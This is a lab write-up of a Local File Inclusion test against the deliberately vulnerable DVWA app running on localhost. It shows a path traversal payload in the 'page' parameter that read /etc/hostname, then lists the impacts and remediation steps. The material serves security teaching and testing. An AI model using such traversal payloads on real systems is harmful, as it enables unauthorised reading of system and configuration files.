# Local File Inclusion (LFI)
Local File Inclusion occurs when an application uses user-controlled input to include or access local files without adequate path validation. 
Improper handling of file paths can allow an attacker to access files outside the intended application directory.

## Target

- Application: Damn Vulnerable Web Application (DVWA)
- Security Level: Low
- Endpoint: `/vulnerabilities/fi/`
- HTTP Method: GET
- Parameter: `page`
- CWE: CWE-22 (Path Traversal)
- OWASP Mapping: A01:2021 – Broken Access Control (relevant access-control weakness)

## Test Performed

### 1. Baseline Testing

The baseline request used the following parameter:

```text
?page=file1.php
```

The application successfully displayed the content of File 1.

**Evidence: Baseline Response**

![Baseline Response](../evidence/F1.png)

---

![Baseline Response](../evidence/F2.png)

---
![Baseline Response](../evidence/F3.png)



### 2. Successful Local File Inclusion Testing

The following URL was tested in the local DVWA environment:

```text
http://localhost:4280/vulnerabilities/fi/?page=../../../../../etc/hostname
```

The application response displayed the container hostname:

```text
71bd419d1901
```

This confirmed that the application accessed a local file outside its intended application page directory.

**Evidence: Successful File Inclusion**

![Successful LFI](../evidence/brpFli.png)



## Result

Directory traversal through the `page` parameter allowed the application to access `/etc/hostname` outside its intended application page directory.

Additionally, PHP warnings exposed internal filesystem path information during the initial failed attempt.

## Security Impact

- Disclosure of system information.
- Exposure of application configuration files.
- Unauthorised access to readable local files.
- Disclosure of internal filesystem paths.


## Remediation

- Map user selections to a fixed allowlist of permitted files.
- Canonicalise paths and ensure they remain within the intended application directory.
- Reject unexpected path input and traversal attempts.
- Avoid displaying filesystem paths or PHP warnings to users.
- Apply least-privilege filesystem permissions.
- Configure secure error handling and logging.
